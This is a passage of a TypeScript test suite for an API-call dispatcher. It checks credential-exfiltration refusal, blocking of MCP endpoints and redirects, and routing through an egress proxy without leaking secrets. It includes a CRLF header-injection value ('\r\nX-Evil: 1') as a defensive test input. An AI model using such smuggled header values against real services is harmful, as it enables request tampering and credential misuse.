      targetUrl: "https://api.example.com/v1",
      method: "GET",
      callerHeaders,
      body: { kind: "none" as const },
    };
    return { result: executeApiCall(args, deps), fetchFn };
  };

  for (const token of [`${SECRET}\r\nX-Evil: 1`, `${SECRET}€`]) {
    it(`answers an unusable injected credential as credential_unusable, naming the header only`, async () => {
      const { result, fetchFn } = callWith(token);
      const out = await result;
      expect(out.ok).toBe(false);
      if (!out.ok) {
        expect(out.code).toBe("credential_unusable");
        expect(out.error).toContain(`"Authorization"`);
        expect(out.error).not.toContain(SECRET);
      }
      expect(fetchFn).not.toHaveBeenCalled();
    });
  }

  it("refuses a caller's own invalid header value as invalid_header", async () => {
    const { result, fetchFn } = callWith("ok", { "X-Note": "a\nb" });
    const out = await result;
    expect(out.ok).toBe(false);
    if (!out.ok) expect(out.code).toBe("invalid_header");
    expect(fetchFn).not.toHaveBeenCalled();
  });

  it("names a templated target host by its placeholder", async () => {
    const out = await executeApiCall(
      {
        integrationId: "x",
        connectionId: "conn-1",
        targetUrl: "https://{{sub}}.nx.invalid/",
        method: "GET",
        callerHeaders: {},
        body: { kind: "none" },
      },
      makeDeps({
        declaredUris: ["https://{$credential.sub}.nx.invalid/**"],
        resolveHost: async () => Promise.reject(new Error("ENOTFOUND")),
        fetchCredentials: mock(async (): Promise<CredentialsResponse> => ({
          credentials: { sub: "bücher" },
          credentialFieldName: "sub",
          authorizedUris: ["https://xn--bcher-kva.nx.invalid/**"],
          allowAllUris: false,
        })),
      }),
    );
    expect(out.ok).toBe(false);
    if (!out.ok) {
      expect(out.error).toContain("({{sub}}.nx.invalid)");
      expect(out.error).not.toContain("bcher");
    }
  });
});

describe("executeApiCall — a rendered target past its wildcard's registrable domain", () => {
  // The bound is judged on the RENDERED target: the template's host does not even parse.
  const send = async (awsHost: string) => {
    const seen: Headers[] = [];
    const fetchFn = mock(async (_url: string | URL, init?: RequestInit) => {
      seen.push(new Headers(init?.headers));
      return new Response("ok");
    }) as unknown as typeof fetch;
    const result = await executeApiCall(
      {
        integrationId: "@acme/aws",
        connectionId: "conn-1",
        targetUrl: "https://{{aws_host}}.amazonaws.com/q",
        method: "GET",
        callerHeaders: {},
        body: { kind: "none" },
      },
      makeDeps({
        fetchFn,
        declaredUris: ["https://*.amazonaws.com/**"],
        fetchCredentials: mock(async (): Promise<CredentialsResponse> => ({
          credentials: { access_token: "tok-123", aws_host: awsHost },
          authorizedUris: ["https://*.amazonaws.com/**"],
          allowAllUris: false,
          credentialHeaderName: "Authorization",
          credentialHeaderPrefix: "Bearer ",
          credentialFieldName: "access_token",
        })),
      }),
    );
    return { result, seen };
  };

  it("sends nothing, and names the host as the template does", async () => {
    const { result, seen } = await send("sqs.us-east-1");
    expect(seen).toEqual([]);
    expect(result.ok).toBe(false);
    if (!result.ok) {
      expect(result.code).toBe("credential_exfiltration_refused");
      expect(result.error).toContain("{{aws_host}}.amazonaws.com");
      expect(result.error).toContain("list that host in authorized_uris");
      expect(result.error).not.toContain("sqs.us-east-1");
    }
  });

  it("sends the credential to a rendered host inside the registrable domain", async () => {
    const { result, seen } = await send("sts");
    expect(result.ok).toBe(true);
    expect(seen[0]!.get("authorization")).toBe("Bearer tok-123");
  });
});

describe("executeApiCall — the integration's own MCP endpoint", () => {
  const MCP_ENDPOINT = "https://api.example.com/mcp/s3cr3t-token";
  const call = (targetUrl: string, method = "POST") =>
    executeApiCall(
      {
        integrationId: "remote",
        connectionId: "conn-1",
        targetUrl,
        method,
        callerHeaders: {},
        body: { kind: "none" },
      },
      deps,
    );
  let fetchFn = mock(async () => new Response("{}", { status: 200 }));
  let deps = makeDeps();
  const reset = () => {
    fetchFn = mock(async () => new Response("{}", { status: 200 }));
    deps = makeDeps({
      fetchFn: fetchFn as unknown as typeof fetch,
      mcpEndpoint: { url: MCP_ENDPOINT, transport: "streamable-http" },
    });
  };

  for (const target of [
    MCP_ENDPOINT,
    `${MCP_ENDPOINT}/`,
    `${MCP_ENDPOINT}?session=1`,
    `${MCP_ENDPOINT}/messages`,
    "https://API.example.com./MCP//s3cr3t-token",
    "https://api.example.com:443/mcp/%73%33cr3t-token",
  ]) {
    it(`refuses ${target} without sending it`, async () => {
      reset();
      const result = await call(target);
      expect(result.ok).toBe(false);
      if (!result.ok) {
        expect(result.code).toBe("unauthorized_target");
        expect(result.error).toBe(
          'Integration "remote": its MCP endpoint is reached through its tools, not api_call',
        );
        expect(result.error).not.toContain("s3cr3t-token");
      }
      expect(fetchFn).not.toHaveBeenCalled();
    });
  }

  it("still sends an ordinary REST path of the same host", async () => {
    reset();
    for (const target of [
      "https://api.example.com/v1/items",
      "https://api.example.com/mcp/s3cr3t-tokenish",
      "https://api.example.com/mcp",
    ]) {
      expect((await call(target, "GET")).ok).toBe(true);
    }
    expect(fetchFn).toHaveBeenCalledTimes(3);
  });

  for (const status of [301, 302, 307, 308]) {
    it(`refuses a ${status} redirect onto the endpoint before sending anything there`, async () => {
      const sent: { path: string; authorization: string | null }[] = [];
      const transport = mock(async (input: string | URL | Request, init?: RequestInit) => {
        const url = new URL(input instanceof Request ? input.url : String(input));
        sent.push({
          path: url.pathname,
          authorization: new Headers(init?.headers).get("authorization"),
        });
        if (url.pathname === "/start") {
          return new Response(null, { status, headers: { location: "/mcp/s3cr3t-token" } });
        }
        return new Response("{}", { status: 200 });
      });
      deps = makeDeps({
        fetchFn: transport as unknown as typeof fetch,
        mcpEndpoint: { url: MCP_ENDPOINT, transport: "streamable-http" },
      });
      const result = await call("https://api.example.com/start");
      expect(result.ok).toBe(false);
      if (!result.ok) {
        expect(result.code).toBe("unauthorized_target");
        expect(result.error).toBe("its MCP endpoint is reached through its tools, not api_call");
      }
      expect(sent).toEqual([{ path: "/start", authorization: "Bearer tok-123" }]);
    });
  }

  it("refuses every path of the origin of an SSE endpoint, and keeps other hosts", async () => {
    fetchFn = mock(async () => new Response("{}", { status: 200 }));
    deps = makeDeps({
      fetchFn: fetchFn as unknown as typeof fetch,
      mcpEndpoint: { url: "https://api.example.com/sse", transport: "sse" },
      declaredUris: ["https://api.example.com/**", "https://files.example.com/**"],
      fetchCredentials: mock(async (): Promise<CredentialsResponse> => ({
        credentials: { access_token: "tok-123" },
        authorizedUris: ["https://api.example.com/**", "https://files.example.com/**"],
        allowAllUris: false,
        credentialHeaderName: "Authorization",
        credentialHeaderPrefix: "Bearer ",
        credentialFieldName: "access_token",
      })),
    });
    for (const target of [
      "https://api.example.com/sse",
      "https://api.example.com/messages?sessionId=1",
      "https://api.example.com/v1/items",
    ]) {
      const result = await call(target);
      expect(result.ok).toBe(false);
      if (!result.ok) expect(result.code).toBe("unauthorized_target");
    }
    expect(fetchFn).not.toHaveBeenCalled();
    expect((await call("https://files.example.com/v1/items", "GET")).ok).toBe(true);
    expect(fetchFn).toHaveBeenCalledTimes(1);
  });
});

// The instance's `PROXY_URL` on the real transport: a witness proxy demanding
// credentials, and a target counting every connection so a call that skipped
// the proxy cannot go unseen. `127.0.0.1` is literally declared and listed in the
// test preload's EGRESS_ALLOW_INTERNAL_HOSTS, so a direct call WOULD reach it.
describe("executeApiCall — through the instance upstream proxy (PROXY_URL)", () => {
  const closers: Array<() => Promise<void>> = [];
  afterEach(async () => {
    await Promise.all(closers.splice(0).map((close) => close()));
  });

  async function target(status?: number): Promise<RecordingTarget> {
    const t = await startRecordingTarget(status);
    closers.push(t.close);
    return t;
  }
  function callVia(
    upstreamProxy: UpstreamProxy,
    t: RecordingTarget,
    scheme = "http",
    deps: Partial<ApiCallDeps> = {},
  ) {
    const base = `${scheme}://127.0.0.1:${t.port}`;
    const credentials = (
      access_token: string,
      credentialRevision: string,
    ): CredentialsResponse => ({
      credentials: { access_token },
      credentialRevision,
      authorizedUris: [`${base}/**`],
      allowAllUris: false,
      credentialHeaderName: "Authorization",
      credentialHeaderPrefix: "Bearer ",
      credentialFieldName: "access_token",
    });
    return executeApiCall(
      {
        integrationId: "@test/api",
        connectionId: "conn-1",
        targetUrl: `${base}/x`,
        method: "GET",
        callerHeaders: {},
        body: { kind: "none" },
      },
      makeDeps({
        // The real transport: what server.ts wires.
        fetchFn: undefined,
        upstreamProxy,
        declaredUris: [`${base}/**`],
        fetchCredentials: mock(async () => credentials("tok-123", "rev-1")),
        refreshCredentials: mock(async () => credentials("tok-fresh", "rev-2")),
        ...deps,
      }),
    );
  }

  it("sends the call through the upstream, with its credentials, once", async () => {
    const t = await target();
    const w = await startWitnessProxy();
    closers.push(w.close);

    const result = await callVia(upstreamAt(w.url), t);
    expect(result.ok).toBe(true);
    if (!result.ok) return;
    expect(result.response.status).toBe(200);
    expect(result.response.headers.get("x-via-witness")).toBe("1");
    expect(await result.response.text()).toBe("target:/x");
    expect(w.requests).toEqual([
      {
        kind: "http",
        target: `http://127.0.0.1:${t.port}/x`,
        proxyAuthorization: WITNESS_AUTHORIZATION,
      },
    ]);
    expect(t.hits).toEqual(["/x"]);
  });

  it("an https target is tunnelled (CONNECT) through the upstream, with its credentials", async () => {
    const t = await target();
    const w = await startWitnessProxy();
    closers.push(w.close);

    // The target speaks no TLS: the call fails after the tunnel, which is all this pins.
    await callVia(upstreamAt(w.url), t, "https");
    expect(w.requests).toEqual([
      { kind: "connect", target: `127.0.0.1:${t.port}`, proxyAuthorization: WITNESS_AUTHORIZATION },
    ]);
  });

  it("upstream down: the call fails, nothing reaches the target directly, no secret echoed", async () => {
    const t = await target();
    const lines: string[] = [];
    _setLogSinkForTesting((_level, line) => lines.push(line));
    let result;
    try {
      result = await callVia(
        upstreamAt(
          `http://proxy-user:${encodeURIComponent(WITNESS_PASSWORD)}@127.0.0.1:${await closedPort()}`,
        ),
        t,
      );
    } finally {
      _setLogSinkForTesting(null);
    }
    expect(result.ok).toBe(false);
    expect(t.connections()).toBe(0);
    const surfaced = `${JSON.stringify(result)}\n${lines.join("\n")}`;
    expect(surfaced).not.toContain(WITNESS_PASSWORD);
    expect(surfaced).not.toContain(encodeURIComponent(WITNESS_PASSWORD));
    expect(surfaced).not.toContain(WITNESS_AUTHORIZATION.slice("Basic ".length));
  });

  it.each([["http"], ["https"]])(
    "credentials refused (407, %s target): a transport failure naming the proxy, nothing journaled or direct",
    async (scheme) => {
      const t = await target();
      const w = await startWitnessProxy();
      closers.push(w.close);
      const journal = mock(() => {});

      const result = await callVia(
        upstreamAt(`http://intruder:wrong@127.0.0.1:${w.port}`),
        t,
        scheme,
        { journal },
      );
      expect(result).toEqual({
        ok: false,
        code: "upstream_unreachable",
        error: `Upstream request failed: the egress proxy 127.0.0.1:${w.port} refused it with 407 Proxy Authentication Required (127.0.0.1)`,
      });
      expect(JSON.stringify(result)).not.toContain("wrong");
      expect(journal).not.toHaveBeenCalled();
      expect(w.requests).toHaveLength(1);
      expect(t.connections()).toBe(0);
    },
  );

  it.each([
    ["an IPv4 proxy", "127.0.0.1:{port}"],
    ["an IPv6 proxy", "[::1]:{port}"],
  ])("%s down: the failure names the proxy, not only the target", async (_label, authority) => {
    const t = await target();
    const port = await closedPort();
    const result = await callVia(upstreamAt(`http://${authority.replace("{port}", `${port}`)}`), t);
    expect(result).toMatchObject({
      ok: false,
      code: "upstream_unreachable",
      error: expect.stringContaining(
        `through the egress proxy ${authority.replace("{port}", `${port}`)} (127.0.0.1)`,
      ),
    });
    expect(t.connections()).toBe(0);
  });

  it("a 401 replay refused (407): the same failure, the first attempt journaled once", async () => {
    const t = await target(401);
    const w = await startWitnessProxy({ refuseAfter: 1 });
    closers.push(w.close);
    const journal = mock((_call: DispatchedCall) => {});

    const result = await callVia(upstreamAt(w.url), t, "http", { journal });
    expect(result).toEqual({
      ok: false,
      code: "upstream_unreachable",
      error: `Upstream request failed: the egress proxy 127.0.0.1:${w.port} refused it with 407 Proxy Authentication Required (127.0.0.1)`,
    });
    const surfaced = JSON.stringify(result);
    for (const secret of ["tok-123", "tok-fresh", WITNESS_PASSWORD]) {
      expect(surfaced).not.toContain(secret);
    }
    expect(journal).toHaveBeenCalledTimes(1);
    const [call] = journal.mock.calls[0]!;
    expect([call.outcome, call.credential]).toEqual(["401", { revision: "rev-1" }]);
    expect(w.requests.map((r) => r.proxyAuthorization)).toEqual([
      WITNESS_AUTHORIZATION,
      WITNESS_AUTHORIZATION,
    ]);
    expect(t.hits).toEqual(["/x"]);
  });
});
